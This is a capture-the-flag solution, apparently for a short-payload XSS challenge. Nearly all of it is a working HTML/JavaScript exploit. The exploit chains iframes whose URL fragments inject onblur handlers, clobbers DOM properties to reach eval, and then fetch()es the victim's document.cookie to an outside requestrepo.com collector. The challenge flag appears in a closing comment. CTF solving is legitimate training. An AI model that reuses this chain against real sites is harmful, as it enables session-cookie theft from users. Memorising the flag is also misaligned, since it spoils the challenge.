chall is about: https://terjanq.me/solutions/joaxcar-golf-11.html

# solve

```html
<body></body>
<script>
  const HOST = "https://e4f6846e-9fbd-466d-8a31-a6e058ad3d7d.challs.x3c.tf:1337/";
  const LEAK = "http://....requestrepo.com/";

  function frame(js, name = '') {
    const html = `<form id=z tabindex=0 onblur=${js}><img id=attributes>`;

    const iframe = document.createElement("iframe");
    iframe.src = HOST + "#" + encodeURIComponent(html);
    iframe.name = name;
    document.body.appendChild(iframe);

    return iframe;
  }
  async function run(iframe) {
    iframe.src = iframe.src.split("#")[0] + "#z";
    await new Promise(r => setTimeout(r, 100));
  }

  const frames = [
    frame(``, `\
w=open('${HOST}');
setTimeout(() => fetch('${LEAK}' + encodeURIComponent(w.document.cookie)), 2000);`
),
    frame(`top.A.x=top`),
    frame(`x.B.x=x[0]`, 'A'),
    frame(`x.d=x.name`, 'B'),
    frame(`top.X.x=top`),
    frame(`x.Y.x=x[0]`, 'X'),
    frame(`x.eval(x.d)`, 'Y'),
    frame(``),
  ];

  onload = async () => {
    for (const frame of frames) {
      await run(frame);
      await new Promise(r => setTimeout(r, 300));
    }
  };
  // x3c{s1xty_ch4r4ct3rs_0f_pur3_p41n}
</script>
```